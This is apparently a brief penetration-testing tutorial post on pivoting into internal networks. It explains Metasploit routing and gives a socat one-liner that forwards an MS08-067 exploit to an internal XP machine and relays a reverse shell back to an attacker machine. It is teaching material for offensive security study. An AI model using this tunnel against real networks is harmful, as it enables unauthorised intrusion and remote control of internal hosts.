Creating tunnels to reach internal network assets is essential if trying to enumerate/exploit target machines behind a dmz. Multiple tools/features can be utilized to do so. This skillset is also essential to pivoting.

The Metasploit Framework simplifies this with the Add Route feature (NOTE: In order to utilize this feature you must have a meterpreter session.)

https://www.offensive-security.com/metasploit-unleashed/pivoting/

We can also build our own tunnels (if a meterpreter sessions is unavailable or unwanted...clear text pivoting) with a tool called socat.

socat tcp-listen:8000,reuseaddr,fork tcp:(internal asset):445 && socat tcp-listen:2244,reuseaddr,fork tcp:(attacker machine):1234

The above command will set up a listener on port 8000 and forward to the designated internal IP address on port 445. It will also listen on port 2244 and forward packets to the designated attacker machine on port 1234....Which is to say you could send MS08-067 to the pivot machine on port 8000 (it will then target the internal XP box on port 445) and then get a reverse connection from the internal XP box to port 2244 on the pivot box which will fork it to port 1234 for your reverse tcp stager...Pretty tricky! But not very useful. This is a lot of work that can be automated very easily for other tools. This is just a perfect clear text example of building tunnels and utilizing them.
